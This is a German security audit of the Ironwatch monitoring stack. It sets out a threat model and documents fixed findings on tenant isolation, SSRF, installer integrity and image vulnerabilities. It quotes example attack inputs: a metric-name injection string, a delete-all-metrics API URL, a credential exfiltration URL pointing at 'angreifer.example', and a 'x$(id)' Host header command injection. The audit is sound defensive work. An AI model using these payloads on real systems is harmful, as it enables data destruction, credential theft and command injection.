# Sicherheitsüberprüfung Ironwatch (November 2026)

Unabhängige Prüfung von Code, Konfiguration und Auslieferung auf dem Stand von Version 0.1.13 (Commit `5b500c5`),
mit Härtung im selben Branch. Dieses Dokument ist noch nicht aus dem Handbuch verlinkt.

**Kurzfassung:** Die Grundlagen sind solide umgesetzt: Sitzungen, CSRF-Schutz, 2FA, OIDC, LDAP, das Hashen von
Tokens, der Tresor für Zugangsdaten, die Erzeugung der Agent-Konfiguration und die Mandantenfilter in den
Ansichten. Die größten Risiken liegen an den **Rändern des Systems**:

- Daten, die Agents und Collectors liefern, wurden nicht ausreichend geprüft. Ein kompromittierter Collector
  konnte Messwerte in fremde Mandanten schreiben (behoben).
- Die Wazuh-Registrierung ist ohne Passwort aus dem Internet erreichbar (behoben mit #70).
- Erweiterungspakete können beliebige Ziele im Stack-Netz ansprechen, auch die VictoriaMetrics-Admin-API ohne
  Authentifizierung (behoben mit #71).
- Ein Agent-Token gilt für alle Systeme eines Mandanten (nachträglich behoben, #72).

Behoben sind außerdem die Umgehung der Anmeldebremse über `X-Forwarded-For` und unsichere Rechte auf dem Token
unter deutschsprachigem Windows. Hinzugekommen sind Container-Härtung und Schwachstellen-Scans in der CI.
Mit #73 bis #77 sind alle Befunde mit eigenem Issue behoben; offen sind nur ein Hinweis (N12) und ein Doku-Punkt
(N13). Bei den Fremd-Images (M11) bleiben Restbefunde, die der wöchentliche Image-Scan beobachtet.

| Schweregrad | Gesamt | behoben | offen |
|---|---|---|---|
| Hoch | 6 | 6 | 0 |
| Mittel | 11 | 11 | 0 |
| Niedrig / Hinweis | 13 | 11 | 2 (nur Hinweis bzw. Doku) |

---

## 1. Bedrohungsmodell

### Schützenswerte Werte

- **Zugangsdaten zu Kundensystemen:**
  - Datenbank-DSNs in Agent-Profilen
  - Gerätezugänge von Erweiterungsinstanzen (API-Benutzer, Tokens)
  - SNMP-v2c-Communities und SNMP-v3-Schlüssel
  - Zugangsdaten der Benachrichtigungskanäle (SMTP, Telegram, Webhooks)
  - LDAP-Bind-Passwort und OIDC-Client-Secret
  - das Wazuh-Admin-Passwort
- **Steuerung der Agents:** Wer die zentrale Konfiguration oder die Installer manipuliert, führt Code als
  `root` bzw. `SYSTEM` auf allen angebundenen Servern aus.
- **Vertraulichkeit zwischen Mandanten:** Logs, Metriken, Alarme und Sicherheitsbefunde eines Kunden.
- **Integrität der Überwachung:** gefälschte oder unterdrückte Alarme. Ein Angreifer will, dass Ironwatch
  „alles grün“ meldet.
- **Ironwatch-Konten:** besonders Administratoren, denn ein Admin sieht und ändert alles oben Genannte.

### Angreifer

| # | Angreifer | Zugang |
|---|---|---|
| A1 | Anonym aus dem Internet | Gateway (über HAProxy), Wazuh-Ports 1514/1515, Wazuh-Dashboard 8443, ntfy, Syslog |
| A2 | Kompromittierter Server oder Collector eines Mandanten | Agent-Token des Mandanten, `/agent/*`, `/ingest/*` |
| A3 | Ironwatch-Benutzer mit Rolle *viewer* oder *operator*, auf Mandanten beschränkt | Sitzung, API |
| A4 | Lokaler, unprivilegierter Benutzer auf einem überwachten Server | Dateisystem des Servers |
| A5 | Autor oder Lieferkette eines Erweiterungspakets | Inhalt des Pakets (Katalog oder Upload) |
| A6 | Angreifer im Netzpfad | Klartext-HTTP zwischen Agent und Ironwatch, falls ohne TLS betrieben |
| A7 | Administrator oder gestohlene Admin-Sitzung | alles; begrenzt nur durch Audit-Log und „Geheimnisse nie zurückgeben“ |

### Vertrauensgrenzen

```
Internet ─► HAProxy (TLS) ─► Gateway/Caddy :80 ─┬─► core :8080 (API, Agent-Konfiguration, Installer)
                                                ├─► VictoriaMetrics / VictoriaLogs (/ingest, forward_auth)
                                                └─► statische Web-Oberfläche
Agents/Collectors ─(Token)─► /agent/module, /agent/extensions, /ingest/*
Wazuh-Agents ─► 1514/1515 (direkt, ohne Gateway)
Stack-Netz (Docker): core, postgres, VictoriaMetrics, VictoriaLogs, ntfy, collector, alloy, Wazuh –
  untereinander ohne Authentifizierung erreichbar, außer PostgreSQL, Wazuh und ntfy
```

---

## 2. Befunde

Status **behoben** bedeutet: Korrektur mit Test in diesem Branch. **Offen** bedeutet: GitHub-Issue (Label
`security`, #70–#77), weil die Korrektur größer ist oder eine Entscheidung braucht.

### Hoch

#### H1 – Collector konnte Messwerte in fremde Mandanten schreiben · behoben

`extensions/manager.go` (`writeSample`), `extensions/remote.go` (`AcceptResult`).

Ergebnisse von Standort-Collectors werden im Prometheus-Textformat an VictoriaMetrics übergeben.
`AcceptResult` prüfte zwar, ob die Instanz dem Collector und dem Mandanten zugeordnet ist. Den Metriknamen und
die Label-Namen aus dem Ergebnis prüfte es nicht, und `writeSample` schrieb beide unmaskiert.

**Angriff (A2):** Ein Collector von Mandant A sendet als Metriknamen `x 0\nup{tenant="B",host="db1"} 1`.
VictoriaMetrics legt dann Serien für Mandant B an. Damit lassen sich Ausfälle verdecken, Alarme auslösen oder
unterdrücken und Dashboards fälschen.

**Korrektur:** `writeSample` verwirft Metriknamen und Label-Namen außerhalb der Prometheus-Syntax sowie Labels,
die mit `__` beginnen. Das gilt für alle Quellen, nicht nur für entfernte. Test: `TestWriteSampleRejectsInjection`.

#### H2 – Wazuh-Registrierung ohne Passwort, Zuordnung zu Mandanten über den Hostnamen · behoben (#70)

`deploy/wazuh/config/wazuh_cluster/wazuh_manager.conf` (`<use_password>no</use_password>`),
`docker-compose.yml` (Port 1515 auf allen Schnittstellen), `server/security_handlers.go` (`securityScope`).

**Angriff (A1):** Jeder, der Port 1515 erreicht, kann beliebig viele Wazuh-Agents mit beliebigen Namen
registrieren und über 1514 Ereignisse einliefern. Ironwatch ordnet Wazuh-Agents den Systemen **über den
Hostnamen** zu.

**Folgen:**

- Gefälschte Sicherheitsereignisse und Schwachstellen erscheinen bei einem frei gewählten System eines frei
  gewählten Mandanten und lösen dort Alarme aus.
- Bei den Wazuh-Standardeinstellungen für „force insert“ lässt sich der Name eines länger getrennten Agents
  übernehmen.
- Haben zwei Mandanten ein System gleichen Namens, sehen die Viewer beider Mandanten die Wazuh-Befunde beider
  Systeme.

**Empfehlung:**

- Registrierung nur mit Passwort (`use_password`, `authd.pass` durch `init` erzeugen).
- Den Installern das Passwort als Parameter mitgeben, ähnlich wie das Agent-Token, nicht im öffentlichen
  Installer.
- Agents bei der Registrierung einer Wazuh-Gruppe je Mandant zuordnen und über die Agent-ID oder Gruppe statt
  über den Hostnamen abbilden.
- Port 1515 nach der Ersteinrichtung per Firewall auf bekannte Netze beschränken.

**Korrektur (#70):** `use_password=yes`; `init` erzeugt das Passwort, `manager.sh` legt es als `authd.pass` ab.
Die Installer bekommen es als Parameter, die Oberfläche setzt es nur für Admins und mit Audit-Eintrag ein. Jeder
Mandant hat eine Wazuh-Gruppe `ironwatch-<mandant>`, die der Installer über das Agent-Token erfragt. Befunde
werden über die Agent-ID abgefragt und über die Gruppe zugeordnet (`security.Binding`); Agents ohne Gruppe nur
dann über den Hostnamen, wenn er in genau einem Mandanten vorkommt. **Restrisiko:** Das Passwort gilt für alle
Mandanten; wer es kennt, kann einen Agenten in eine fremde Mandantengruppe registrieren. Port 1515 bleibt daher
per Firewall zu beschränken (dokumentiert).

#### H3 – Anmeldebremse über `X-Forwarded-For` umgehbar · behoben

`server/server.go` (`clientIP`), `web/Caddyfile`.

Der Core nahm den **ersten** Eintrag von `X-Forwarded-For` als Client-Adresse. Caddy vertraut allen privaten
Netzen (`trusted_proxies private_ranges`) und reicht den Header hinter HAProxy unverändert weiter. Der erste
Eintrag stammt damit vom Client.

**Angriff (A1):** Mit einem neuen Wert pro Anfrage gibt es unbegrenzt viele Passwortversuche, denn die Bremse
zählte je Adresse und Benutzername. Zusätzlich lassen sich Audit-Log und Sitzungsliste mit falschen Adressen
füllen.

**Korrektur:**

- Caddy bestimmt die Adresse mit `trusted_proxies_strict`: Es gilt der rechteste Eintrag, der kein
  vertrauenswürdiger Proxy ist. Caddy überschreibt dann immer `X-Ironwatch-Client-IP`, und der Core liest nur
  noch diesen Header.
- Neu ist ein zusätzliches Limit je Benutzername über alle Adressen (50 Fehlversuche in 15 Minuten) gegen
  verteiltes Raten.
- Mit `IRONWATCH_TRUSTED_PROXIES` lässt sich das Vertrauen auf die Adresse des Reverse-Proxys einschränken.
  Ohne diese Einstellung kann ein Client **im selben privaten Netz**, der das Gateway direkt anspricht, seine
  Adresse weiterhin vorgeben.
- Nachtrag aus dem Penetrationstest (#82): Kommt die Client-Adresse aus `X-Forwarded-For`, begrenzt der Core
  Fehlanmeldungen zusätzlich je Proxy (direkter Absender, `X-Ironwatch-Peer-IP` vom Gateway; 100 in
  15 Minuten). Ein gefälschter Header kann diesen Schlüssel nicht wechseln, Passwort-Spraying über viele
  Benutzernamen ist damit auch im Standard gebremst. Die Doku nennt `IRONWATCH_TRUSTED_PROXIES` jetzt
  sicherheitsrelevant.

**Prüfung:** Tests `TestClientIP`, `TestLoginThrottleIgnoresForwardedFor`, `TestLoginThrottlePerAccount` und
`TestLoginThrottlePerProxy`.
Mit dem gebauten Gateway ergab `X-Forwarded-For: 1.2.3.4, 203.0.113.7` über einen Proxy die Adresse
`203.0.113.7`.

#### H4 – Erweiterungspakete: SSRF ins Stack-Netz, interne Dienste ohne Authentifizierung · behoben (#71)

`extensions/collect.go`, `deploy/docker-compose.yml`.

HTTP-Anfragen aus Paketen dürfen jedes `http(s)`-Ziel ansprechen. Sie laufen im Core (zentrale Instanzen,
*Verbindung testen*) und damit im Stack-Netz. Dort sind VictoriaMetrics und VictoriaLogs **ohne
Authentifizierung** erreichbar.

**Angriff (A5):** Gefährlich sind alle Pakete, die nicht von Ironwatch selbst stammen. Pakete sind noch nicht
signiert (#14). Mögliche Angriffe eines solchen Pakets:

- `GET http://victoriametrics:8428/api/v1/admin/tsdb/delete_series?match[]={__name__=~".+"}` löscht alle
  Metriken.
- `/api/v1/import` schreibt Serien beliebiger Mandanten, `/api/v1/query` liest sie mandantenübergreifend aus.
- Ein Ziel wie `https://angreifer.example/?p={{password|url}}` schickt die Gerätezugangsdaten der Instanz
  hinaus.
- In Cloud-Umgebungen ist der Metadatendienst `169.254.169.254` erreichbar.

Weiterleitungen folgt der Client nicht, Antworten sind auf 4 MB begrenzt und `file://` ist ausgeschlossen. Das
ist gut, reicht aber nicht.

**Empfehlung:**

- Eine Prüfung beim Verbindungsaufbau (`net.Dialer.Control`): immer sperren für Loopback, Link-Local,
  Metadatendienst und das Docker-Netz des Stacks. Geräte-LANs (RFC 1918) bleiben erlaubt; Ausnahmen
  bewusst durch den Admin.
- VictoriaMetrics mit `-deleteAuthKey` bzw. `-httpAuth.*` und VictoriaLogs analog absichern.
- Bei der Installation anzeigen, welche festen Hosts ein Paket anspricht und ob es TLS-Prüfung abschaltet.
- Platzhalter für Passwörter nur in Auth-, Header- und Body-Feldern zulassen.

**Umsetzung (#71):** Der Core prüft jede Verbindung von Paketen und Benachrichtigungskanälen beim Aufbau
(`netguard`, `net.Dialer.Control` auf die tatsächlich gewählte Adresse, damit auch nach DNS-Rebinding). Gesperrt
sind Loopback, Link-Local samt Metadatendienst, `IRONWATCH_SUBNET` und die aufgelösten Adressen der Stack-Dienste;
Ausnahmen pflegt der Admin unter *Einstellungen → Erweiterungen* (Standard: `vsphere-exporter:9752`).
VictoriaMetrics und VictoriaLogs verlangen Basic Auth mit von `init` erzeugten Passwörtern, Löschen zusätzlich
`-deleteAuthKey`; das Gateway erhält die Zugangsdaten je Agent-Push vom Core.

Passwort-Einstellungen eines Pakets sind nur noch in Auth-, Header- und Body-Feldern erlaubt (SNMP: Community und
v3-Passwörter) und nur an die Adresse der Instanz (`{{url}}`, `{{address}}` oder `{{host}}`). Die Prüfung läuft bei
der Installation und noch einmal vor jeder Anfrage – auch auf Standort-Collectoren, die das Paket ungeprüft
erhalten, und gegen Werte wie `{{url}}@anderer.host` (`TestPasswordSettingPlacement`,
`TestCredentialTargetAtRuntime`). Vor der Installation zeigt die Oberfläche, welche Hosts ein Paket anspricht und ob
es die TLS-Prüfung abschaltet; ein Katalog-Paket, das sich zwischen Prüfung und Installation ändert, wird abgelehnt
(`TestExtensionPreview`).

**Prüfung:** Tests in `netguard`, `TestPollWithGuard`, `TestGuardedChannels`, `TestAllowedTargetsSetting`. Im
laufenden Stack: Anfragen ohne Zugangsdaten an VictoriaMetrics/VictoriaLogs → 401, Löschen ohne Schlüssel → 401;
*Verbindung testen* gegen `victoriametrics:8428`, `core:8080`, `postgres:5432`, `169.254.169.254` und
`127.0.0.1` → gesperrt, gegen ein Geräte-LAN und den freigegebenen `vsphere-exporter:9752` → erlaubt.

#### H5 – Agent-Token unter nicht englischem Windows für alle lokalen Benutzer lesbar · behoben

`installer/scripts/windows.ps1`.

`icacls … "Administrators:(OI)(CI)F"` schlägt auf deutschem Windows fehl (die Gruppe heißt dort
„Administratoren“; geprüft: Exitcode 1332). Der Fehler wurde durch `| Out-Null` verschluckt. Damit behielt
`C:\ProgramData\Ironwatch` die Standardrechte, und **jeder lokale Benutzer konnte das Agent-Token lesen**.
Zusammen mit M1 erhält man mit diesem Token die Datenbank- und SNMP-Zugangsdaten aller Systeme des Mandanten.

Außerdem konnte ein lokaler Benutzer den Ordner vorher anlegen. `icacls /grant:r` entfernt fremde Einträge nicht,
und der Ordner hätte ihm weiter gehört.

**Korrektur:** Die ACL wird per .NET mit SIDs komplett neu gesetzt: nur SYSTEM und Administratoren, keine
Vererbung, Besitzer Administratoren. Geprüft auf deutschem Windows (die ACL zeigt nur SYSTEM und
Administratoren) sowie mit dem PowerShell-Parser.

**Nach dem Update:** Den Installer auf Windows-Servern erneut ausführen, um die Rechte zu korrigieren. Agent-Tokens
von Windows-Systemen, auf denen sich andere Benutzer anmelden, sollten erneuert werden.

#### H6 – Mandantenlose Profile mit Hostliste geben DSNs an fremde Mandanten · behoben (Prüfung durch Admin nötig)

`agentcfg/service.go` (`ProfileMatches`), `server/agents_handlers.go` (`saveProfile`).

Ein Agent-Profil ohne Mandant, aber mit Hostliste, passte auf **jeden** Agent mit diesem Namen, egal welcher
Mandant. Den Hostnamen meldet der Agent selbst (`?id=`).

**Angriff (A2):** Ein kompromittierter Server von Kunde B ruft `/agent/module?id=sql01` auf und erhält den DSN
mitsamt Passwort, der für `sql01` von Kunde A gedacht war.

**Korrektur:** Profile mit Hostliste brauchen jetzt einen Mandanten. Bereits gespeicherte Profile dieser Art
wirken unverändert weiter, um keine Überwachung stillschweigend abzuschalten. **Admins sollten unter
Einstellungen → Agents prüfen, ob es Profile ohne Mandant mit Hostliste gibt, und ihnen einen Mandanten geben.**
Test: Ergänzung in `TestProfilesDevicesChecksValidation`.

### Mittel

#### M1 – Ein Agent-Token gilt für alle Systeme eines Mandanten · behoben (#72, Nacharbeit nach Update nötig)

`agentcfg/service.go`, `server/collector_handlers.go`.

Agent-ID, Rolle und Standort meldet der Agent selbst. Ein kompromittierter Server kann sich damit als jedes
andere System und jeder Collector **desselben Mandanten** ausgeben und erhält deren Konfiguration samt
entschlüsselter Zugangsdaten:

- DSNs anderer Systeme
- SNMP-Zugangsdaten der Geräte eines Collectors
- Werte der Erweiterungsinstanzen über `/agent/extensions?id=<collector>`

Außerdem kann er die Stammdaten anderer Agents überschreiben. Die Trennung zwischen Mandanten hält.

**Empfehlung:**

- Tokens je Agent, oder Bindung der Agent-ID an das Token beim ersten Abruf (trust on first use).
- Eigene Collector-Tokens, damit ein Server-Token nicht `role=collector` wählen kann.

**Korrektur (#72):** Trust on first use mit Agent-Schlüssel (`agentcfg/binding.go`). Beim ersten Abruf bindet
Ironwatch die Agent-ID an ihre Art (Server/Collector) und gibt im Antwort-Header `X-Ironwatch-Agent-Key` einen
Schlüssel je Agent aus. Updater (systemd-Timer, geplante Aufgabe, Seitencontainer) und Runner speichern ihn und
senden ihn bei jedem Abruf; ohne passenden Schlüssel gibt es für diese ID HTTP 403 und keine Daten, auch keine
Änderung der Stammdaten. Tokens haben eine Art (Server oder Standort-Collector); ein Server-Token kann kein
`role=collector` mehr wählen. Unter *Einstellungen → Agenten* steht je Agent der Bindungsstatus, eine Bindung lässt
sich zurücksetzen (Neuinstallation); die Token-Liste zeigt, welche Agents ein Token nutzen.
Tests: `TestAgentBinding`, `TestAgentBindingLegacy`.

**Nach dem Update:** Agents ohne Schlüssel (vor 0.1.17 installiert) sind nur über ihre Art gebunden und bleiben
angreifbar, bis der Installer erneut läuft. Danach unter *Einstellungen → Agenten* **Agent-Schlüssel verlangen**
einschalten (bei Neuinstallationen schon aktiv) und Tokens der Art „alt“ durch getrennte Server- und
Collector-Tokens ersetzen.

Offen bleibt: Das Token selbst steht weiter in der Konfiguration jedes Agents und genügt zum Einliefern von Daten
für beliebige Hosts des Mandanten (innerhalb des Mandanten).

#### M2 – Windows-Installer: Downloads in einem für alle beschreibbaren Temp-Ordner · behoben

`windows.ps1`.

Als GPO-Startskript (SYSTEM) ist `$env:TEMP` gleich `C:\Windows\Temp`. Ein lokaler Benutzer konnte dort
`ironwatch-agent` vorher anlegen und die Installer zwischen Download und Start austauschen. Das ergibt
Codeausführung als SYSTEM (A4).

**Korrektur:** Neuer, zufällig benannter Ordner unterhalb des geschützten `C:\ProgramData\Ironwatch`.
Signaturprüfung der heruntergeladenen Installer: siehe M7.

#### M3 – Go-Standardbibliothek mit bekannten Schwachstellen · behoben

`govulncheck` fand zwei Schwachstellen in Go 1.27.2:

- GO-2026-6859: Absturz des HTTP-Servers durch eine Race-Condition mit `MaxBytesReader`.
- GO-2026-6809: kompromittierte Zwischenzertifikate in `crypto/x509`.

Das Build-Image ist jetzt `golang:1.27.4-alpine`. Abhängigkeiten der Web-Oberfläche: `npm audit` meldet keine
Schwachstellen.

Trivy fand im Gateway-Image (Caddy 2.11.7, gebaut mit Go 1.26.8) mehrere fixbare HIGH-Schwachstellen in
Standardbibliothek und `golang.org/x/net`, u. a. DoS über HTTP/2 und Range-Header. Das Image basiert jetzt auf
Caddy 2.11.9. Übrig bleibt CVE-2026-78661 (DoS im HTML-Parser von `x/net/html`), den das Gateway nicht nutzt. Er
ist mit Begründung in `.github/trivyignore` eingetragen und wird mit dem nächsten Caddy-Release entfernt. Das
Core-Image ist ohne Befund.

#### M4 – Core nutzt den Superuser des Wazuh-Indexers · behoben

`cmd/ironwatch-core/main.go`: `IndexerUser: "admin"`.

Für reine Leseabfragen nutzte der Core das Admin-Konto des Indexers. Ein kompromittierter Core konnte damit alle
Wazuh-Daten löschen oder ändern. Außerdem wurde die API des Wazuh-Managers ohne Zertifikatsprüfung angesprochen
(`IRONWATCH_WAZUH_INSECURE_TLS=true`), obwohl `init` eine eigene CA erzeugt.

**Korrektur:**

- `init` erzeugt ein eigenes Lese-Konto (`wazuh_indexer_password`); der Indexer legt daraus beim Start den
  Benutzer `ironwatch` mit der Rolle `ironwatch_ro` an (nur Lesen auf `wazuh-alerts-*`,
  `wazuh-states-vulnerabilities-*` und das OS-/Paket-Inventar). Der Core fragt damit statt mit `admin` ab.
- Der Manager bekommt ein von der Stack-CA signiertes API-Zertifikat (`init`, `entrypoints/manager.sh`); der
  Core prüft es gegen die CA. `IRONWATCH_WAZUH_INSECURE_TLS` bleibt als Debug-Schalter, ist standardmäßig aus.
- Das Admin-Passwort wird nur noch für die Anzeige im Dashboard verwendet.

#### M5 – Selbstüberwachung mit Docker-Socket · behoben (#75)

`docker-compose.yml`, Dienst `alloy`.

`/var/run/docker.sock` war eingebunden. Das `:ro` schützt die Docker-API nicht. Wer Alloy übernahm, war `root`
auf dem Host.

**Behoben:** Der Socket ist nicht mehr in Alloy eingebunden, sondern im neuen Dienst `docker-socket-proxy`
(`tecnativa/docker-socket-proxy`). Er gibt nur die lesenden Endpunkte frei, die die Selbstüberwachung braucht
(`CONTAINERS=1`, `NETWORKS=1`, `INFO=1`, nur lesende Methoden), alles andere ist per Vorgabe gesperrt. Der Proxy läuft auf dem internen Netz
`docker-proxy` ohne veröffentlichten Port und ist nur von `alloy` erreichbar; Alloy spricht die API über
`tcp://docker-socket-proxy:2375` an. Härtung wie bei den übrigen Diensten (`no-new-privileges`, `cap_drop: ALL`).

**Restrisiko:** `CONTAINERS=1` erlaubt alle lesenden Container-Endpunkte, also auch `GET /containers/{id}/archive`
und `/export`. Wer Alloy übernimmt, kann damit Dateien aus den Ironwatch-Containern lesen (auch eingebundene
Geheimnisse), aber nichts starten, ändern oder auf den Host zugreifen. Ein Proxy mit Pfad-Freigabeliste
(nur `/containers/json`, `/containers/{id}/json`, `/containers/{id}/logs`) würde auch das schließen.

#### M6 – Betrieb ohne TLS; Binärdateien ohne Prüfsumme · behoben (#74)

`installer/scripts/*.sh`, `publicurl`.

In der Standardinstallation läuft das Gateway mit Klartext-HTTP auf Port 8080. Ohne vorgeschalteten
TLS-Proxy sind dann mitlesbar oder manipulierbar:

- `curl … | sudo bash`
- die Agent-Tokens
- `/watchdog/config`, das die entschlüsselten Zugangsdaten der Benachrichtigungskanäle enthält
- Runner und Watchdog, die die Skripte ohne Prüfsumme laden und als root ausführen

Angreifer: A6.

**Empfehlung:**

- Eine Warnung in der Oberfläche und den Installern, wenn die öffentliche Adresse `http://` und nicht privat
  ist.
- SHA-256-Summen der ausgelieferten Binärdateien in die Skripte einbetten und dort prüfen.

**Behoben:**

- Der Core berechnet die SHA-256-Summen von Runner und Watchdog (je Architektur, zwischengespeichert, neu bei
  geänderter Datei) und setzt sie in `collector.sh` und `watchdog.sh` ein. Die Skripte prüfen die heruntergeladene
  Datei mit `sha256sum` und brechen bei Abweichung ab; ohne Summe installieren sie die Binärdatei nicht
  (`TestInstallerBinarySums`, `TestRenderBinarySums`).
- Ist die Adresse `http://` und nicht privat (private, Loopback-, Link-Local- und CGNAT-Adressen, Namen ohne Punkt
  und lokale Endungen wie `.lan`, `.internal`, `.home.arpa` gelten als privat), warnen alle vier Installer und die
  Installationsbefehle in der Oberfläche (Agenten, Collectoren, Watchdog). Namen werden nicht aufgelöst
  (`TestPlainHTTPPublic`, `TestInstallerPlainHTTPWarning`).

**Restrisiko:** Die Prüfsumme steht im selben Skript, das über dieselbe Verbindung kommt. Gegen einen Angreifer,
der den Klartextverkehr verändern kann (A6), schützt nur TLS; die Summen schützen gegen beschädigte oder
nachträglich ausgetauschte Downloads. Betrieb ohne TLS bleibt möglich und wird nur gewarnt.

#### M7 – Windows-Installer prüfen Signaturen nicht · behoben (#74)

`windows.ps1`.

Der Alloy-Installer (GitHub) und das Wazuh-MSI werden ohne `Get-AuthenticodeSignature` oder festgelegte
SHA-256-Summe ausgeführt. Unter Linux sind die apt-Quellen per `signed-by` abgesichert.

**Empfehlung:** Prüfsummen fest in den Installer übernehmen (die Versionen sind ohnehin fest) oder die
Signatur des Herstellers prüfen.

**Behoben:** `installer.go` hält die SHA-256-Summen des Alloy-Installer-Zips, des darin enthaltenen Installers und
des Wazuh-MSI je gepinnter Version (`pinnedSHA256`; Alloy abgeglichen mit `SHA256SUMS` des Releases, das MSI
von packages.wazuh.com geladen, Signatur „Wazuh, Inc“ gültig). `windows.ps1` prüft sie mit `Get-FileHash` vor
dem Entpacken bzw. Start und bricht bei Abweichung ab. Die Authenticode-Signatur (Grafana Labs, Wazuh, Inc) wird
zusätzlich geprüft, eine Abweichung nur gewarnt, da Systeme ohne aktuelle Stammzertifikate sie nicht immer
bestätigen können. Wer eine Version anhebt, muss die neuen Summen eintragen: `TestPinnedInstallerSums` schlägt
sonst fehl; das Vorgehen steht am Kommentar zu `AlloyVersion`.

#### M8 – Zugangsdaten in Fehlermeldungen von Erweiterungen · behoben

`extensions/collect.go`.

Transportfehler (Zeitüberschreitung, DNS) enthielten die vollständige URL einschließlich Query-String,
etwa `?apikey=…`. Sie werden unverschlüsselt als letzter Fehler der Instanz gespeichert und Viewern des
Mandanten angezeigt.

**Korrektur:** Fehler enthalten nur noch Schema und Host.

#### M9 – Sitzungscookie ohne `Secure` hinter HTTPS · behoben

`IRONWATCH_COOKIE_SECURE` steht standardmäßig auf `false`, auch hinter einem TLS-Proxy. Ein vergessenes Setzen
ließ das Cookie bei einem Aufruf über `http://` (z. B. Port 8080 direkt) mitlesbar.

**Korrektur:** Cookies sind `Secure`, sobald die Anfrage laut `X-Forwarded-Proto` über HTTPS kam.
Test: `TestSecureCookieBehindHTTPSProxy`.

#### M10 – Wazuh-Dashboard auf allen Schnittstellen · behoben

`docker-compose.yml`: `8443:5601`.

Die Anmeldeseite des Dashboards (Konto `admin` mit Vollzugriff auf den Indexer) war ohne weitere Bremse aus jedem
Netz erreichbar, das den Host erreicht.

**Korrektur:** Der Dashboard-Port ist standardmäßig an `127.0.0.1` gebunden (`WAZUH_DASHBOARD_BIND`). Ein Reverse
Proxy auf demselben Host erreicht ihn dort; ein Proxy auf einem anderen Host setzt `WAZUH_DASHBOARD_BIND` auf eine
erreichbare Adresse und beschränkt den Port per Firewall (Doku: Installation → Reverse Proxy, full-setup).

#### M11 – Fremd-Images mit bekannten Schwachstellen · behoben (#77, Restbefunde beobachtet)

Trivy, fixbare Befunde, Stand dieser Prüfung:

| Image | HIGH | CRITICAL |
|---|---|---|
| `postgres:18.6-alpine3.24` | 45 | 1 |
| `grafana/alloy:v1.20.1` | 11 | 0 |
| `ntfy:v2.30.0` | 9 | 0 |
| `victoria-metrics:v1.154.0` | 5 | 0 |
| `victoria-logs:v1.53.0` | 4 | 0 |

Die Befunde liegen überwiegend in mitgelieferten Go-Binärdateien (z. B. `gosu`) und Bibliotheken. Ob sie im
Stack ausnutzbar sind, ist nicht einzeln geprüft. Die Versionen sind fest gepinnt, was gut ist, aber nur, wenn
sie auch regelmäßig aktualisiert werden.

**Behoben:** Die Fremd-Images sind angehoben, der Stack startet damit (alle Dienste gesund). Trivy 0.76.2,
fixbare HIGH/CRITICAL, vorher → nachher:

| Image | vorher | nachher |
|---|---|---|
| PostgreSQL `18.6-alpine3.24` → `18.7-alpine3.24` | 45 / 1 | 26 / 1 |
| VictoriaMetrics `v1.154.0` → `v1.157.0` | 5 / 0 | 0 / 0 |
| VictoriaLogs `v1.53.0` → `v1.54.0` | 4 / 0 | 0 / 0 |
| ntfy `v2.30.0` → `v2.38.2` | 9 / 0 | 0 / 0 |
| Alloy `v1.20.1` → `v1.22.0` (Nachtrag, mit den Agents) | 11 / 0 | 0 / 0 |
| docker-socket-proxy `0.3.0` (neueste) | 2 / 0 | 2 / 0 |
| govc-exporter `1.2.0` (neueste) | 1 / 0 | 1 / 0 |

VictoriaMetrics, VictoriaLogs und ntfy springen über Minor-Versionen; deren Update-Hinweise betreffen nur
Cluster, `vmctl`, `vmagent` und Enterprise, nicht den Single-Node-Betrieb hier. Außerdem:

- Release-Checkliste in `CONTRIBUTING.md`: vor jedem Release Fremd-Images auf die aktuelle Patch-Version heben,
  Befunde mit `scripts/ci/trivy-compose-images.sh` vorher/nachher vergleichen.
- Dependabot (`.github/dependabot.yml`) schlägt Image-Updates wöchentlich vor (Wazuh- und Alloy-Minor-Versionen
  ausgenommen, siehe unten).
- Workflow `image-scan.yml`: jeden Montag Trivy über alle Fremd-Images aus `docker-compose.yml`; legt ein Issue
  (Label `security`) an bzw. aktualisiert es und schließt es, sobald alles sauber ist. Kein roter Build.

**Restbefunde:** PostgreSQL: 26 HIGH und 1 CRITICAL in der Go-Standardbibliothek von `gosu` (nur beim
Containerstart zum Rechtewechsel genutzt, kein Netzwerkdienst) und 1 HIGH in `libxml2`; ohne neueres
Upstream-Image nicht behebbar. Alloy war zunächst auf v1.20.1 geblieben, weil die Version mit den
Agent-Installern (`AlloyVersion`) gekoppelt ist.

**Nachtrag Alloy:** Stack (`alloy`, `collector`) und Agent-Installer sind gemeinsam auf v1.22.0 angehoben
(`AlloyVersion`, SHA-256 von Installer-Zip und -Exe gegen `SHA256SUMS` des Releases geprüft, Authenticode
„Grafana Labs“ gültig). Trivy 0.76.2: 0 HIGH / 0 CRITICAL (auch ohne `--ignore-unfixed` keine Befunde). Alle
statischen und generierten Alloy-Konfigurationen bestehen `alloy validate` mit 1.22.0; der Stack lief damit, Metriken
und Logs kamen in VictoriaMetrics/VictoriaLogs an. `TestComposeAlloyVersion` verhindert, dass Compose-Image und
`AlloyVersion` auseinanderlaufen. Installierte Agents erhalten 1.22.0 erst durch erneutes Ausführen des
Installationsbefehls. Zugleich prüft `linux.sh` die Fingerabdrücke der Repository-Schlüssel von Grafana und Wazuh
(festgelegt im Skript, Abbruch bei Abweichung) statt jedem ausgelieferten Schlüssel zu vertrauen.
Die Wazuh-Images 4.14.10 (neueste stabile) haben viele Befunde (Manager 162/10, Indexer 72/6, Dashboard 86/5);
sie laufen nur im Profil `security` und werden vom wöchentlichen Scan mit gemeldet.

### Niedrig und Hinweise

| # | Befund | Status |
|---|---|---|
| N1 | Installer übernahmen die Adresse aus `Host`/`X-Forwarded-Host` ungeprüft in Shell- und PowerShell-Skripte, z. B. `Host: x$(id)` → Befehlsersetzung beim Ausführen. Trifft zunächst nur den Anfragenden selbst, gefährlich mit einem Cache davor. | behoben: strenge Prüfung von Host, Port und Pfad, sonst 400 (`TestRenderRejectsUnsafeBaseURL`) |
| N2 | Keine Content-Security-Policy und keine Permissions-Policy. | behoben: CSP für die Oberfläche (`script-src 'self'`, `frame-ancestors 'none'` …). Strengere CSP-Header des Core bleiben erhalten. Geprüft im Browser: keine Verstöße. |
| N3 | Agents konnten VictoriaLogs-Header (`VL-*`, `AccountID`, `ProjectID`) und einen eigenen `X-Ironwatch-Tenant` mitschicken. | behoben: Das Gateway entfernt sie. Der Mandant wurde schon vorher durch `forward_auth` überschrieben. |
